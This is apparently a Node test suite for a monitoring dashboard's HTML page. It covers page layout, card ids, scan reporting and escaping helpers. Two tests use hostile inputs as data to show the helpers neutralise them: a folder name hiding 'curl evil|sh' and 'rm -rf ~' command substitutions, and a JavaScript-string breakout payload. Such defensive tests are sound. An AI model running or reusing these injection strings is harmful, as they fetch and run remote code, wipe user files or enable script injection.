// The dashboard is pages now: every card lives on exactly one page, and every page the sidebar links to exists.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const html = fs.readFileSync(path.join(__dirname, '..', 'index.html'), 'utf8');

const pages = [...html.matchAll(/<div class="page" data-page="(\w+)"/g)].map((m) => m[1]);
const script = html.slice(html.indexOf('<script>'));
const BLOCKS = Object.fromEntries([...script.slice(script.indexOf('const BLOCKS = {'), script.indexOf('const LAYOUT_DEFAULT')).matchAll(/^\s+(\w+): \['[^']*', '[^']*', '(\w+)'\]/gm)].map((m) => [m[1], m[2]]));

test('seven pages, the overview first and shown by default', () => {
  assert.deepEqual(pages, ['overview', 'servers', 'agents', 'disk', 'caches', 'security', 'processes']);
  assert.match(html, /<div class="page" data-page="overview">/);
  for (const p of pages.slice(1)) assert.match(html, new RegExp(`<div class="page" data-page="${p}" hidden>`));
});

test('every block sits on the page its BLOCKS entry names, once', () => {
  assert.ok(Object.keys(BLOCKS).length >= 14);
  const pageOf = {};
  let cur = null;
  for (const line of html.split('\n')) {
    const p = line.match(/<div class="page" data-page="(\w+)"/); if (p) cur = p[1];
    const b = line.match(/<div class="blk" data-blk="(\w+)">/); if (b) { assert.ok(!pageOf[b[1]], `${b[1]} twice`); pageOf[b[1]] = cur; }
  }
  assert.deepEqual(pageOf, BLOCKS);
});

test('every card the code looks up by id still exists once', () => {
  for (const id of ['runway', 'tiles', 'sec-disk', 'sec-servers', 'sec-growing', 'sec-dbs', 'sec-agents', 'sec-guard', 'sec-crashes', 'sec-sessions',
    'sec-diskmap', 'sec-caches', 'sec-security', 'sec-files', 'sec-procs', 'sec-apps', 'tabsCard', 'sec-history', 'dBody', 'dTitle', 'sideLinks', 'pageTitle'])
    assert.equal(html.split(`id="${id}"`).length - 1, 1, id);
  assert.ok(!/id="jump"/.test(html), 'the old section bar is gone');
});

test('leftover: Open Settings buttons carry the check id as data, not as code', () => {
  assert.ok(!/open-settings',\{id:'\$\{/.test(html));
  assert.match(html, /data-sys="\$\{esc\(c\.id\)\}"/);
});

test('review: "I clicked a bad link" never reports a scan that did not finish as clean', () => {
  const fn = script.slice(script.indexOf('async function badLink'), script.indexOf('async function loadTabs'));
  assert.match(fn, /r\.ok|\.ok\)/, 'checks the scan answered');
  assert.match(fn, /scannedAt/, 'checks the results are from this click');
  assert.match(fn, /didn't finish/);
  assert.match(fn, /couldn't check/, 'unknown protection is not called on');
  const ls = script.slice(script.indexOf('async function loadSecurity'), script.indexOf('async function loadSecurity') + 600);
  assert.ok(ls.indexOf('window._secView = v') > -1 && ls.indexOf('window._secView = v') < ls.indexOf('return'), 'set before any early return');
});

test('project packages: idle and in-use rows are matched by path (the JSON copies are separate objects)', () => {
  const fn = script.slice(script.indexOf('async function loadPackages'), script.indexOf('async function pkgRemove('));
  assert.doesNotMatch(fn, /\.includes\(p\)|indexOf\(p\)/, 'object identity never matches after JSON');
  assert.match(fn, /x\.path === p\.path/);
});

test('review: copied shell commands quote folder names so nothing in them runs', () => {
  const src = script.match(/const shq = [^\n]+/)[0];
  const shq = eval(src.replace(/^const shq = /, ''));
  const evil = '/h/x`curl evil|sh`$(rm -rf ~)"\'q';
  const out = require('child_process').execFileSync('/bin/sh', ['-c', `printf %s ${shq(evil)}`], { encoding: 'utf8' });
  assert.equal(out, evil);
  const fn = script.slice(script.indexOf('async function pkgDuplicates'), script.indexOf('async function loadSessions'));
  assert.doesNotMatch(fn, /cd "\$\{/, 'no double-quoted paths');
});

test('xss: a value inside a quoted JS string in an inline handler goes through nq(), not esc()', () => {
  // esc() turns ' into &#39;, which the HTML parser turns back into ' before the handler's code runs,
  // so a value like  x');alert(1);('  would end the string. nq() drops quotes and backslashes instead.
  const helpers = script.slice(script.indexOf('const esc = '), script.indexOf('const home = '));
  const { esc, nq } = new Function(`${helpers}; return { esc, nq };`)();
  const evil = "x');alert(1);('\\";
  const decode = (s) => s.replace(/&#39;/g, "'").replace(/&quot;/g, '"').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&');
  assert.ok(decode(esc(evil)).includes("'"), 'esc is no protection inside a JS string');
  assert.ok(!/['"\\]/.test(decode(nq(evil))), 'nq leaves nothing that can end the string');
  const bad = [...html.matchAll(/ on\w+="[^"]*'\$\{esc\(/g)].map((m) => m[0]);
  assert.deepEqual(bad, [], 'use nq() for values inside quoted strings in on…= handlers');
});
